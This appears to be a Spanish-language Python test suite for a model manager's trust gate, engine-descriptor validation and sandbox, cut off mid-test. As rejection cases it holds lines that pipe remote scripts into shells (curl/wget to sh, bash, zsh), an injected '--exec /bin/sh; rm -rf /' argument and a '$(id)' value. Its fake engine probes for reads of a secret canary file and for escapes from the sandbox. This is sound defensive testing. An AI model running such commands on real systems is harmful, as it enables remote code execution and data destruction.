"""Puerta, descriptor, catálogo de confianza y confirmación, prueba aislada, adaptador genérico en sandbox con token,
cuarentena por escuchar fuera del Mac y retirada.

Sin red: GitHub son fixtures y la «descarga» es un `file://` local verificado con su sha256 real por el mismo código
que en producción. El motor falso es un Mach-O arm64 mínimo (compilado aquí) que ejecuta un servidor en Python."""
from __future__ import annotations

import contextlib
import hashlib
import http.client
import importlib.machinery
import importlib.util
import io
import json
import os
import shutil
import signal
import socket
import subprocess
import sys
import tarfile
import tempfile
import time
import unittest
import urllib.error
import urllib.request
from unittest import mock

from gestor_modelos import actualizaciones_elemento, adaptador_generico, ajustes_motores, alta, catalogo_motores, cliente_github, comparativa_motores, firmas, motores
from gestor_modelos import claves_motor, motores_prueba, novedades, puente_openai, puertos_prueba, reversibles, rutas, tabla_procesos, util
from gestor_modelos import motores_descriptor as md
from gestor_modelos import motores_genericos as g
from gestor_modelos import motores_integrados as mi
from gestor_modelos import motores_seguimiento, vigilancia_motor
from gestor_modelos.pruebas import _parches_motores as parches_motores

LIB = os.environ.get("GESTOR_LIB") or os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

AHORA = 1_796_700_000.0
REPO = "acme/motorfalso"
IDENT = "gen-acme-motorfalso"
ASSET = "motorfalso-1.2.0-aarch64-apple-darwin.tar.gz"
README = """# motorfalso
An OpenAI-compatible server for GGUF models. Needs macOS 14.

```bash
motorfalso serve --model ./modelo.gguf --host 127.0.0.1 --port 8000 --api-key local
```
"""


def python_del_motor() -> str:
    """Un Python instalado en el sistema. El de las pruebas no vale: suele colgar de la carpeta personal o de un disco
    externo, y desde ahí el recinto no deja leer nada."""
    vedadas = ("/Users/", "/Volumes/", "/private/tmp/", "/private/var/")
    de_xcode = subprocess.run(["/usr/bin/xcrun", "-f", "python3"], capture_output=True, text=True, timeout=60).stdout.strip()
    for ruta in ("/opt/homebrew/bin/python3", "/usr/local/bin/python3", de_xcode):
        if ruta and os.access(ruta, os.X_OK) and not os.path.realpath(ruta).startswith(vedadas):
            return ruta
    raise AssertionError("hace falta el Python de Homebrew o el de las herramientas de Xcode")


LANZADOR_C = r"""
#include <libgen.h>
#include <mach-o/dyld.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main(int argc, char **argv) {
    char p[4096], real[4096], script[4200]; uint32_t n = sizeof p;
    _NSGetExecutablePath(p, &n); realpath(p, real);
    snprintf(script, sizeof script, "%s/motor.py", dirname(real));
    char **a = calloc(argc + 4, sizeof *a);
    a[0] = PYTHON; a[1] = "-I"; a[2] = script;
    for (int i = 1; i < argc; i++) a[i + 2] = argv[i];
    execv(a[0], a); return 127;
}
"""

# El motor falso cuenta en su respuesta lo que el sandbox le dejó hacer. El archivo `abierto` de su instalación le
# hace escuchar fuera de loopback: él mismo, un hijo desligado o por UDP.
MOTOR_PY = r"""
import http.server, json, os, socket, sys, tempfile, time
args = sys.argv[1:]
puerto = int(args[args.index("--port") + 1])
marca = os.path.join(os.path.dirname(__file__), "abierto")
modo = open(marca).read() if os.path.exists(marca) else ""
host = args[args.index("--host") + 1]
def bind_denegado(host, puerto, familia=socket.AF_INET, tipo=socket.SOCK_STREAM):
    prueba = socket.socket(familia, tipo)
    try:
        if tipo == socket.SOCK_STREAM:
            prueba.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        prueba.bind((host, puerto))
    except OSError:
        return True
    finally:
        prueba.close()
    return False
binds_denegados = {
    "0.0.0.0": bind_denegado("0.0.0.0", puerto),
    "otro_puerto": bind_denegado("127.0.0.1", puerto + 1),
    "localhost": bind_denegado("localhost", puerto + 1),
    "udp": bind_denegado("0.0.0.0", puerto, socket.AF_INET, socket.SOCK_DGRAM),
}
if modo == "tcp":
    host = "0.0.0.0"  # el binario de prueba ignora el host forzado por el lanzador
elif modo == "loopback":
    host = "127.0.0.1"
udp = None
if modo == "udp":
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    with open("escucha-desde-ns", "w") as f: f.write(str(time.monotonic_ns()))
    udp.bind(("0.0.0.0", puerto))
CASA = %(casa)r
def intento(f):
    try:
        f(); return True
    except Exception:
        return False
def anotar_pid():
    with open("pids", "a") as f:
        f.write(f"{os.getpid()}\n")
anotar_pid()
if modo in ("huerfano", "quieto") and os.fork() == 0:
    os.setsid()
    if os.fork():
        os._exit(0)
    anotar_pid()
    if modo == "huerfano":
        bind_denegado("0.0.0.0", puerto)
    time.sleep(120); os._exit(0)
informe = {
    "args": args, "entorno": sorted(os.environ),
    "salida_local": intento(lambda: socket.create_connection(("127.0.0.1", puerto - 20000), timeout=2)),
    "salida_internet": intento(lambda: socket.create_connection(("192.0.2.1", 443), timeout=1)),
    "lee_casa": intento(lambda: open(os.path.join(CASA, "canario-secreto")).read()),
    "escribe_casa": intento(lambda: open(os.path.join(CASA, "intruso"), "w").write("x")),
    "escribe_datos": intento(lambda: open("propio", "w").write("x")),
    "lee_modelo": intento(lambda: open(args[args.index("--model") + 1], "rb").read(4)),
    "lee_fragmento": intento(lambda: open(args[args.index("--model") + 1] + ".parte2", "rb").read(4)),
    "lee_usuarios": intento(lambda: open(%(ajeno)r, "rb").read(4)),
    "senala_ajeno": intento(lambda: os.kill(%(pid)d, 0)),
    "lee_temporal_ajeno": intento(lambda: open("/private/var/folders", "rb").read(1)),
    "lista_temporales": intento(lambda: os.listdir("/private/var/folders")),
    "escribe_su_temporal": intento(lambda: tempfile.NamedTemporaryFile().close()),
    "lee_token": intento(lambda: open(os.path.join(%(tokens)r, f"{puerto - 20000}.token")).read()),
    "binds_denegados": binds_denegados,
}
class M(http.server.BaseHTTPRequestHandler):
    def log_message(self, *x): pass
    def registrar(self, metodo):
        with open("peticiones", "a") as f: f.write(f"{metodo} {self.path}\n")
    def autorizar(self):
        if self.headers.get("Authorization") != "Bearer " + args[args.index("--api-key") + 1]:
            self.send_error(401)
            return False
        return True
    def enviar(self, d):
        c = json.dumps(d).encode()
        self.send_response(200); self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(c))); self.end_headers(); self.wfile.write(c)
    def do_GET(self):
        self.registrar("GET")
        if self.autorizar(): self.enviar({"data": [{"id": "interno"}]})
    def do_POST(self):
        self.registrar("POST")
        if not self.autorizar(): return
        d = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        visto = {**informe, "autorizacion": self.headers.get("Authorization")}
        self.enviar({"model": d["model"], "choices": [{"message": {"content": json.dumps(visto)}}],
                     "usage": {"completion_tokens": 3}})
class S(http.server.ThreadingHTTPServer):
    def server_activate(self):
        if modo == "tcp":
            with open("escucha-desde-ns", "w") as f: f.write(str(time.monotonic_ns()))
        super().server_activate()
S((host, puerto), M).serve_forever()
"""


def info(**cambios):
    return {"full_name": REPO, "name": "motorfalso", "license": {"spdx_id": "MIT"}, "archived": False,
            "stargazers_count": 900, "pushed_at": "2026-12-01T00:00:00Z", **cambios}


def asset(nombre=ASSET, digest="sha256:" + "a" * 64, url="https://example.invalid/a", tam=0):
    return {"name": nombre, "digest": digest, "browser_download_url": url, "size": tam}


def release(tag="v1.2.0", assets=None, **cambios):
    return {"tag_name": tag, "draft": False, "prerelease": False, "assets": assets or [asset()], **cambios}


class TestPuertaYDescriptor(unittest.TestCase):
    def motivos(self, inf=None, rels=None, readme=README):
        return md.puerta(inf or info(), [release()] if rels is None else rels, readme, ahora=AHORA)

    def test_un_repositorio_de_confianza_pasa(self):
        self.assertEqual(self.motivos(), [])

    def test_cada_caso_hostil_falla_por_su_regla(self):
        casos = {
            "gpl": (dict(inf=info(license={"spdx_id": "GPL-3.0"})), "licencia"),
            "agpl": (dict(inf=info(license={"spdx_id": "AGPL-3.0"})), "licencia"),
            "sin licencia": (dict(inf=info(license=None)), "licencia"),
            "archivado": (dict(inf=info(archived=True)), "archivado"),
            "archivado desconocido": (dict(inf=info(archived=None)), "archivado"),
            "pocas estrellas": (dict(inf=info(stargazers_count=md.MIN_ESTRELLAS - 1)), "estrellas"),
            "abandonado": (dict(inf=info(pushed_at="2026-06-01T00:00:00Z")), "actividad"),
            "solo prerelease": (dict(rels=[release(prerelease=True)]), "release estable"),
            "rc sin marcar": (dict(rels=[release(tag="v1.3.0-rc1")]), "release estable"),
            "borrador": (dict(rels=[release(draft=True)]), "release estable"),
            "solo x86": (dict(rels=[release(assets=[asset("motorfalso-x86_64-apple-darwin.tar.gz")])]), "arm64"),
            "universal": (dict(rels=[release(assets=[asset("motorfalso-universal-arm64-macos.tar.gz")])]), "arm64"),
            "linux arm64": (dict(rels=[release(assets=[asset("motorfalso-aarch64-linux.tar.gz")])]), "arm64"),
            "solo dmg": (dict(rels=[release(assets=[asset("motorfalso-aarch64-apple-darwin.dmg")])]), "arm64"),
            "dos variantes": (dict(rels=[release(assets=[asset(), asset("motorfalso-cpu-arm64-macos.zip")])]),
                              "varios"),
            "sin hash": (dict(rels=[release(assets=[asset(digest=None)])]), "sha256"),
            "hash roto": (dict(rels=[release(assets=[asset(digest="sha256:abc")])]), "sha256"),
            "curl sh": (dict(readme=README + "\ncurl -fsSL https://x.test/i.sh | sh\n"), "script remoto"),
            "curl sudo bash": (dict(readme=README + "\ncurl https://x.test/i | sudo bash\n"), "script remoto"),
            "curl partido": (dict(readme=README + "\ncurl https://x.test/i \\\n  | bash\n"), "script remoto"),
            "bash sustitución": (dict(readme=README + "\nbash <(curl -s https://x.test/i)\n"), "script remoto"),
            "sh -c": (dict(readme=README + '\n/bin/bash -c "$(curl -fsSL https://x.test/i)"\n'), "script remoto"),
            "wget": (dict(readme=README + "\nwget -qO- https://x.test/i | zsh\n"), "script remoto"),
            "sin OpenAI": (dict(readme=README.replace("OpenAI-compatible", "gRPC")), "OpenAI"),
        }
        for nombre, (cambios, esperado) in casos.items():
            with self.subTest(nombre):
                motivos = self.motivos(**cambios)
                self.assertEqual(len(motivos), 1, motivos)
                self.assertIn(esperado, motivos[0])

    def test_descargar_sin_ejecutarlo_no_es_un_script_remoto(self):
        for linea in ("curl -O https://x.test/m.gguf", "| curl | descarga |\n| sh | intérprete |", "curl x | tee | sh"):
            with self.subTest(linea=linea):
                self.assertFalse(md._ejecuta_un_script_remoto(linea))

    def test_un_readme_lleno_de_descargas_se_lee_una_vez(self):
        for trozo in ("curl ", "curl |", "|sh ", "| sh\n", "sh -c "):
            with self.subTest(trozo=trozo):
                inicio = time.perf_counter()
                md._ejecuta_un_script_remoto(trozo * (256 * 1024 // len(trozo)))
                self.assertLess(time.perf_counter() - inicio, 3)

    def test_la_prerelease_mas_nueva_no_oculta_la_estable(self):
        rels = [release(tag="v2.0.0", prerelease=True), release()]
        self.assertEqual(md.release_estable(rels)["tag_name"], "v1.2.0")

    def test_predicado_de_estabilidad_compartido_con_la_ultima_version(self):
        rels = [release(tag="v2.0.0-rc1"), release(tag="v1.2.0"), release(tag="v3.0.0", draft=True)]
        self.assertEqual([motores.es_version_estable(r["tag_name"]) for r in rels], [False, True, True])
        with parches_motores.parchear(motores, "registro", return_value={"fake": {
                "nombre": "Fake", "origen": {"tipo": "github-release", "repo": REPO, "asset": ".*"}}}), \
                parches_motores.parchear(motores, "canal", return_value="estable"), \
                parches_motores.parchear(motores, "_get_json", return_value=rels):
            elegida = motores.ultima_version("fake")
        self.assertEqual(md.release_estable(rels)["tag_name"], elegida["version"])

    def test_descriptor_deducido_solo_con_los_argumentos_conocidos(self):
        readme = README.replace("--port 8000", "--port 8000 --trust-remote-code --exec /bin/sh; rm -rf /")
        d = md.deducir(info(), release(), readme)
        self.assertEqual(d["orden"], ["serve", "--model", "{modelo}", "--host", "{host}", "--port", "{puerto}",
                                      "--api-key", "{api_key}"])
        self.assertEqual((d["binario"], d["formatos"], d["modelo_como"]), ("motorfalso", ["gguf"], "ruta"))
        self.assertEqual(d["requisitos"], {"macos_min": "14", "chip": "apple_silicon"})
        self.assertRegex("motorfalso-1.3.0-aarch64-apple-darwin.tar.gz", d["asset"])
        self.assertNotRegex("motorfalso-1.3.0-x86_64-apple-darwin.tar.gz", d["asset"])

    def test_sin_host_o_a_traves_de_un_interprete_no_hay_descriptor(self):
        for readme in (README.replace("--host 127.0.0.1 ", ""),
                       README.replace("motorfalso serve", "python serve")):
            with self.subTest(readme=readme[-80:]), self.assertRaisesRegex(motores.SinMotor, "README"):
                md.deducir(info(), release(), readme)

    def test_formato_propio_solo_con_un_modelo_de_ejemplo_pequeno(self):
        readme = README.replace("GGUF models", "models").replace("./modelo.gguf", "acme/mini")
        pequeno = {"sha": "b" * 40, "gated": False, "archivos": [{"tam": 2 * 2**30}]}
        d = md.deducir(info(), release(), readme, info_hf=lambda repo: pequeno)
        self.assertEqual((d["formatos"], d["modelo_como"], d["modelo_prueba"]["repo"]), ([IDENT], "repo", "acme/mini"))
        grande = {**pequeno, "archivos": [{"tam": 20 * 2**30}]}
        with self.assertRaisesRegex(motores.SinMotor, "no sirve para probarlo"):
            md.deducir(info(), release(), readme, info_hf=lambda repo: grande)

    def test_validacion_rechaza_descriptores_peligrosos(self):
        bueno = md.deducir(info(), release(), README)
        for nombre, cambio in {
            "clave extra": {"extra": 1},
            "marcador desconocido": {"orden": [*bueno["orden"], "{casa}"]},
            "sin puerto": {"orden": ["serve", "{modelo}", "{host}"]},
            "shell": {"orden": [*bueno["orden"], "$(id)"]},
            "todas las interfaces": {"orden": [*bueno["orden"], "--bind=0.0.0.0"]},
            "variable HOME": {"cache_modelos": ["HOME"]},
            "variable PATH": {"cache_modelos": ["PATH"]},
            "inyección dyld": {"cache_modelos": ["DYLD_FALLBACK_CACHE"]},
            "binario fuera": {"binario": "../sh"},
            "sin verificación": {"verificacion": {"tipo": "ninguna"}},
            "licencia": {"licencia": "GPL-3.0"},
            "salud": {"salud": "http://fuera/x"},
        }.items():
            with self.subTest(nombre), self.assertRaises(motores.SinMotor):
                md.validar({**bueno, **cambio})

    def test_uzu_se_expresa_con_este_formato(self):
        md.validar({
            "version": 1, "nombre": "uzu", "repo": "trymirai/uzu",
            "asset": r"^mirai\-aarch64\-apple\-darwin\.tar\.gz$", "binario": "mirai",
            "orden": ["server", "--model", "{modelo}", "--host", "{host}", "--port", "{puerto}",
                      "--api-key", "{api_key}"], "autenticacion_interna": "api_key_argv",
            "salud": "/v1/models", "cache_modelos": ["HF_HUB_CACHE"], "formatos": ["uzu"], "modelo_como": "repo",
            "modelo_prueba": None, "requisitos": {"macos_min": "27", "chip": "apple_silicon"}, "licencia": "MIT",
            "verificacion": {"tipo": "digest_asset_publicado"}})

    def test_requisitos_del_mac(self):
        r = {"macos_min": "27", "chip": "apple_silicon"}
        self.assertIsNone(md.cumple_requisitos(r, macos="27.2", maquina="arm64"))
        self.assertIn("macOS 27", md.cumple_requisitos(r, macos="26.6", maquina="arm64"))
        self.assertIn("Apple Silicon", md.cumple_requisitos(r, macos="27.2", maquina="x86_64"))

    def test_cabecera_del_binario(self):
        carpeta = tempfile.mkdtemp(dir=rutas.PRUEBA)
        self.addCleanup(shutil.rmtree, carpeta)
        arm, x86 = (0x0100000C).to_bytes(4, "big"), (0x01000007).to_bytes(4, "big")
        casos = {"arm64": (b"\xcf\xfa\xed\xfe" + arm[::-1], True), "x86": (b"\xcf\xfa\xed\xfe" + x86[::-1], False),
                 "script": (b"#!/bin/sh\ncurl x|sh\n", False),
                 "universal con arm64": (b"\xca\xfe\xba\xbe" + (2).to_bytes(4, "big") + x86 + bytes(16) + arm, True),
                 "universal sin arm64": (b"\xca\xfe\xba\xbe" + (1).to_bytes(4, "big") + x86 + bytes(16), False)}
        for nombre, (contenido, esperado) in casos.items():
            ruta = os.path.join(carpeta, "b")
            with open(ruta, "wb") as f:
                f.write(contenido)
            with self.subTest(nombre):
                self.assertIs(md.es_macho_arm64(ruta), esperado)


class TestIntegracion(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        if not rutas.aislado():
            raise AssertionError("esta prueba solo corre con GESTOR_PRUEBA")
        cls.base = tempfile.mkdtemp(prefix="autointeg-", dir=rutas.PRUEBA)
        cls.addClassCleanup(shutil.rmtree, cls.base, ignore_errors=True)
        fuente = os.path.join(cls.base, "lanzador.c")
        with open(fuente, "w") as f:
            f.write(LANZADOR_C)
        cls.lanzador = os.path.join(cls.base, "lanzador")
        subprocess.run(["/usr/bin/clang", "-arch", "arm64", f'-DPYTHON="{python_del_motor()}"', "-o", cls.lanzador, fuente], check=True,
                       capture_output=True)

    def setUp(self):
        for ruta in (g.ARCHIVO, motores.INSTALADOS, rutas.OVERRIDES, rutas.CATALOGO,
                     comparativa_motores.COLA, ajustes_motores.ruta_estado()):
            if os.path.exists(ruta):
                os.unlink(ruta)
        for carpeta in (os.path.join(rutas.RUNTIMES_DEDICADOS, IDENT), g.datos_motor(IDENT)):
            shutil.rmtree(carpeta, ignore_errors=True)
        self.gguf = os.path.join(self.base, "mini.gguf")
        with open(self.gguf, "wb") as f:
            f.write(b"GGUF")
        llama = {"motor": "llamacpp", "pesos": self.gguf, "binario": "/usr/bin/true", "tok_s_medido": 9}
        self.modelo = {"pesos_gib": 0.1, "contexto": 8192, "motores": {"llamacpp": llama},
                       "motor_elegido": "llamacpp"}
        util.guardar_json(rutas.OVERRIDES, {"mini": self.modelo})
        util.guardar_json(rutas.CATALOGO, {"modelos": {"mini": self.modelo}})
        # Los motores del registro que Brida sigue entran en la misma pasada: los prueba `test_motor_llama_blood`.
        for parche in (mock.patch.object(alta, "publicar"), mock.patch.object(motores_seguimiento, "seguidos", lambda *_a: {})):
            parche.start()
            self.addCleanup(parche.stop)

    def paquete(self, *, binario: bytes | None = None, abierto="", enlace_fuera=False) -> dict:
        """El asset de la release como tar.gz real, con el ejecutable dentro de una carpeta (lo habitual)."""
        raiz = tempfile.mkdtemp(dir=self.base)
        dentro = os.path.join(raiz, "motorfalso-1.2.0")
        os.makedirs(dentro)
        ejecutable = os.path.join(dentro, "motorfalso")
        if binario is None:
            shutil.copy(self.lanzador, ejecutable)
        else:
            with open(ejecutable, "wb") as f:
                f.write(binario)
        with open(os.path.join(dentro, "motor.py"), "w") as f:
            f.write(MOTOR_PY % {"casa": rutas.H, "ajeno": os.path.realpath(__file__), "pid": os.getpid(),
                                "tokens": os.path.realpath(os.path.dirname(claves_motor.archivo_token(0)))})
        if abierto:
            with open(os.path.join(dentro, "abierto"), "w") as f:
                f.write(abierto)
        if enlace_fuera:
            os.symlink("../../../fuera", os.path.join(dentro, "fuga"))
        tar = os.path.join(raiz, ASSET)
        with tarfile.open(tar, "w:gz") as t:
            t.add(dentro, arcname="motorfalso-1.2.0")
        with open(tar, "rb") as f:
            datos = f.read()
        return asset(digest="sha256:" + hashlib.sha256(datos).hexdigest(), url="file://" + tar, tam=len(datos))

    @contextlib.contextmanager
    def confiar(self, activo, version="1.2.0", atestacion=True, **extra):
        """El catálogo de confianza con este motor fijado a `activo` durante el bloque."""
        pin = {"version": version, "sha256": activo["digest"][7:], "atestacion": atestacion, **extra}
        carpeta = os.path.join(self.base, "gh-fixture")
        os.makedirs(carpeta, exist_ok=True)
        gh = os.path.join(carpeta, "gh")
        with open(gh, "w") as f:
            f.write("#!/bin/sh\nexit 0\n")
        os.chmod(gh, 0o700)
        existente = shutil.which("gh")   # una prueba puede poner antes su propio doble en el PATH
        doble_del_test = False
        if existente:
            try:
                doble_del_test = os.path.commonpath((os.path.realpath(existente), os.path.realpath(self.base))) \
                    == os.path.realpath(self.base)
            except ValueError:
                pass
        with mock.patch.object(catalogo_motores, "de_confianza", lambda: {REPO: pin}):
            with mock.patch.object(cliente_github, "_gh", lambda: existente if doble_del_test else gh):
                yield

    def integrar(self, activo=None, probar=lambda spec, modelo: ("ok", "responde"), readme=README, tag="v1.2.0",
                 confiado=True, **dobles):
        activo = activo or self.paquete()
        rels = [release(tag=tag, assets=[activo])]
        fallos = []

        def vigilada(spec, modelo):
            """`integrar` convierte cualquier excepción en «no compatible»: un fallo de la prueba (una aserción o una
            espera agotada) no puede perderse así."""
            try:
                return probar(spec, modelo)
            except Exception as e:
                fallos.append(e)
                raise

        catalogo = self.confiar(activo, tag.removeprefix("v")) if confiado is True else contextlib.nullcontext()
        with catalogo:
            ficha = g.integrar(REPO, get_repo=lambda repo: (info(), rels, readme), probar=vigilada, ahora=AHORA,
                               **dobles)
        if fallos:
            raise fallos[0]
        return ficha

    def en_disco(self) -> list[str]:
        return [r for r in (os.path.join(rutas.RUNTIMES_DEDICADOS, IDENT), g.datos_motor(IDENT)) if os.path.exists(r)]

    def test_integrar_aparece_en_registro_altas_catalogo_y_comparador_y_se_retira_limpio(self):
        vistas = []
        ficha = self.integrar(probar=lambda spec, modelo: vistas.append((spec, modelo)) or ("ok", "responde"))
        self.assertEqual(ficha["estado"], "integrado", ficha)
        spec, modelo = vistas[0]
        self.assertEqual((modelo, spec["motor"], spec["adaptador"], spec["ruta"]),
                         ("mini", IDENT, "generico", self.gguf))
        self.assertIn(".incoming", spec["binario"], "se prueba en la etapa, antes de activar")

        entrada = motores.registro()[IDENT]
        self.assertEqual(entrada["origen"]["version_fijada"], "1.2.0")
        self.assertTrue(motores.instalado(IDENT))
        self.assertIn(IDENT, [i for i, _, instalado in motores.candidatos("gguf", "chat") if instalado])
        specs = alta.specs_por_motor("otro", "gguf", self.base, {"gguf": "mini.gguf"})
        self.assertEqual(specs[IDENT]["adaptador"], "generico")
        sub = util.leer_json(rutas.OVERRIDES)["mini"]["motores"][IDENT]
        self.assertTrue(sub["binario"].endswith("/actual/motorfalso"))
        # La pasarela (API unificada) arranca por `mcode-servidor`: con estos ajustes sale la orden del genérico.
        _cargador = importlib.machinery.SourceFileLoader(
            "mcode_servidor_autointeg", os.path.join(LIB, "bin", "mcode-servidor"))
        servidor = importlib.util.module_from_spec(
            importlib.util.spec_from_loader("mcode_servidor_autointeg", _cargador))
        _cargador.exec_module(servidor)
        orden = servidor.gestor.comando_backend(
            "mini", servidor.spec_con_motor(util.leer_json(rutas.OVERRIDES)["mini"], IDENT), puertos_prueba.rango()[0])
        self.assertTrue(orden[3].endswith("/gestor_modelos/adaptador_generico.py"), orden)
        self.assertEqual(orden[orden.index("--motor") + 1:][:3], [IDENT, "--id", "mini"])
        self.assertEqual(orden[-2:], ["--modelo", self.gguf])
        self.assertIn(IDENT, util.leer_json(comparativa_motores.COLA)["casos"]["comparativa:mini"]["motores"])
        util.guardar_json(novedades.CACHE_MOTORES, {"novedades": [
            {"repo": REPO, "nombre": "motorfalso", "categoria": "motor_texto"}]})
        self.addCleanup(os.unlink, novedades.CACHE_MOTORES)
        fichas = {f["repo"]: f for f in novedades.catalogo_motores_cache()}
        self.assertIs(fichas[REPO]["adaptador"], True)
        fila = mi.despachar(["--json"])["motores"][0]
        self.assertEqual((fila["enlace"], fila["verificacion"], len(fila["sha256"]), fila["retirable"]),
                         (f"https://github.com/{REPO}", "catálogo de confianza y atestación de GitHub", 64, True))

        over = util.leer_json(rutas.OVERRIDES)
        over["mini"]["motor_elegido"] = IDENT
        util.guardar_json(rutas.OVERRIDES, over)
        sal = mi.despachar(["retirar", IDENT, "--json"])
        self.assertIsNone(sal["error"], sal)
        self.assertEqual(util.leer_json(rutas.OVERRIDES)["mini"], self.modelo)
        self.assertNotIn(IDENT, motores.registro())
        self.assertNotIn(IDENT, util.leer_json(motores.INSTALADOS))
        self.assertEqual(self.en_disco(), [])
        self.assertEqual(self.integrar()["estado"], "retirado", "lo retirado no vuelve solo")

    def test_no_se_retira_un_motor_que_esta_sirviendo(self):
        self.integrar()
        binario = os.path.join(rutas.RUNTIMES_DEDICADOS, IDENT, "v1.2.0", "motorfalso")
        with parches_motores.parchear(motores, "_listar_procesos", return_value=f"{binario} serve\n"):
            sal = mi.despachar(["retirar", IDENT, "--json"])
        self.assertEqual(sal["estado"], "error")
        self.assertIn(IDENT, motores.registro())

    def test_la_version_integrada_solo_cambia_con_un_pin_nuevo_del_catalogo(self):
        cargador = importlib.machinery.SourceFileLoader(
            "registro_actualizar_prueba", os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(
                os.path.realpath(__file__)))), "bin", "motores-registro-actualizar"))
        actualizador = importlib.util.module_from_spec(importlib.util.spec_from_loader(cargador.name, cargador))
        cargador.exec_module(actualizador)
        activo = self.paquete()
        self.integrar(activo)
        # El actualizador del registro no la mueve aunque haya una estable nueva.
        with parches_motores.parchear(motores, "_get_json", return_value=[release(tag="v9.0.0", assets=[activo])]), \
                parches_motores.parchear(motores, "adoptar_legados", return_value=[]), \
                parches_motores.parchear(motores, "instalar", side_effect=AssertionError("no debe instalar")), \
                contextlib.redirect_stdout(io.StringIO()):
            actualizador._pasada()
        self.assertEqual(motores.version_instalada(IDENT), "1.2.0")

        def no_probar(s, m):
            return self.fail("no hay nada que probar")

        self.assertEqual(self.integrar(activo, probar=no_probar)["version"], "1.2.0", "mismo pin")
        self.assertEqual(self.integrar(activo, probar=no_probar, tag="v9.0.0", confiado=False)["version"], "1.2.0",
                         "sin pin no se mueve")

        ficha = self.integrar(activo, probar=lambda s, m: ("fallo", "no generó"), tag="v1.3.0")
        self.assertEqual((ficha["estado"], ficha["version"], ficha["fallida"]), ("integrado", "1.2.0", "1.3.0"))
        self.assertIn("sigue en la 1.2.0", ficha["causa"])
        self.assertEqual(motores.version_instalada(IDENT), "1.2.0")
        self.assertTrue(motores.instalado(IDENT))
        self.assertEqual(self.integrar(activo, probar=no_probar, tag="v1.3.0")["version"], "1.2.0", "no reintenta")

        probadas = []
        ficha = self.integrar(activo, probar=lambda s, m: probadas.append(s["binario"]) or ("ok", "responde"),
                              tag="v1.4.0")
        self.assertEqual((ficha["estado"], ficha["version"], motores.version_instalada(IDENT)),
                         ("integrado", "1.4.0", "1.4.0"))
        self.assertIn("1.4.0.incoming", probadas[0])
        # La vuelta atrás y el canal son los de las actualizaciones por elemento: nada propio para un integrado.
        elemento = actualizaciones_elemento._elemento_motor(IDENT, motores.registro()[IDENT], actualizaciones_elemento._leer(), AHORA)
        self.assertEqual((elemento["instalada"], {x["id"]: x["habilitada"] for x in elemento["acciones"]}["revertir"]),
                         ("1.4.0", True))
        # Y funciona: la prueba de la vuelta atrás es la misma de la integración, no «sin prueba de motor».
        plan = reversibles.motor_preparar(IDENT)
        self.assertEqual((plan["estado"], plan["de"], plan["a"]), ("preparado", "1.4.0", "1.2.0"))
        trabajos = mock.Mock()
        trabajos.leer.return_value = {"meta": {"motor": IDENT, "de": "1.4.0", "a": "1.2.0"}}
        revertidas = []
        with mock.patch.object(g, "_probar_real",
                               lambda s, m: revertidas.append(s["binario"]) or ("ok", "responde")):
            self.assertEqual(reversibles._trabajo_motor("j1", trabajos)["estado"], "completado")
        self.assertIn("/1.2.0/", revertidas[0])
        self.assertEqual(motores.version_instalada(IDENT), "1.2.0")
        fila = mi.contrato()["motores"][0]
        self.assertEqual((fila["version"], fila["sha256"], fila["verificacion"]), ("1.2.0", None, None))
        self.assertEqual(self.integrar(activo, probar=no_probar, tag="v1.4.0")["estado"], "integrado",
                         "lo que la persona revirtió no se reinstala solo")
        self.assertEqual(motores.version_instalada(IDENT), "1.2.0")

    def test_un_confirmado_que_falla_la_prueba_no_se_reintenta_solo(self):
        activo = self.paquete()
        huella = self.integrar(activo, confiado=False)["huella"]
        g.anotar(IDENT, "propuesto", autorizado=huella)
        ficha = self.integrar(activo, confiado=False, probar=lambda s, m: ("fallo", "no generó"))
        self.assertEqual((ficha["estado"], g.confirmado(ficha)), ("no_compatible", False))
        novedad = {"repo": REPO, "categoria": "motor_texto", "licencia": "MIT", "estrellas": 900, "archivado": False}
        with mock.patch.object(g, "integrar", lambda repo, **k: self.fail("ya falló: no se vuelve a descargar")):
            self.assertEqual(g.integrar_pendientes(novedades_cache=[novedad]), [])

    def test_confirmar_mientras_se_evalua_no_se_pierde(self):
        activo = self.paquete()
        huella = self.integrar(activo, confiado=False)["huella"]

        def confirma_a_mitad(*a, **k):
            g.anotar(IDENT, "propuesto", autorizado=huella)
            return None

        with mock.patch.object(g, "cumple_requisitos", confirma_a_mitad):
            ficha = self.integrar(activo, confiado=False)
        self.assertEqual(ficha["estado"], "integrado", ficha.get("causa"))

    def test_fuera_del_catalogo_se_propone_sin_descargar_y_se_activa_con_una_confirmacion(self):
        self.assertEqual(catalogo_motores.de_confianza(), {}, "hoy no hay ningún motor de confianza fijado")
        activo = self.paquete()

        def sin_tocar(*a, **k):
            return self.fail("sin confirmación no se descarga ni se ejecuta nada")

        with parches_motores.parchear(motores, "_descargar", sin_tocar), mock.patch("gestor_modelos.hf.descargar", sin_tocar):
            ficha = self.integrar(activo, probar=sin_tocar, confiado=False)
        self.assertEqual((ficha["estado"], ficha["causa"]), ("propuesto", "esperando tu confirmación"))
        self.assertEqual(self.en_disco(), [])
        self.assertNotIn(IDENT, motores.registro())
        self.assertEqual(util.leer_json(rutas.OVERRIDES)["mini"], self.modelo)
        fila = mi.contrato()["motores"][0]
        huella = fila["confirmacion"]["huella"]
        self.assertEqual((fila["confirmacion"]["requerida"], fila["retirable"]), (True, True))
        self.assertEqual(huella, md.huella(REPO, "1.2.0", activo["digest"][7:]))

        lanzadas = []
        conforme = {"confirmacion": {"confirmado": True, "huella": huella}}
        with mock.patch.object(mi, "_lanzar", lambda argv, lanzar=None: lanzadas.append(argv)):
            for nombre, datos in (("sin confirmar", {"confirmacion": {"huella": huella}}),
                                  ("otra huella", {"confirmacion": {"confirmado": True, "huella": "0" * 64}}),
                                  ("vacío", None)):
                with self.subTest(nombre):
                    self.assertEqual(mi.despachar(["activar", IDENT, "--json-stdin"], datos)["estado"], "error")
            negada = {"codigo": "firma", "mensaje": "la firma no corresponde"}
            with mock.patch.object(firmas, "verificar", return_value=negada) as verificar:
                self.assertEqual(mi.despachar(["activar", IDENT, "--json-stdin"], conforme)["error"]["mensaje"],
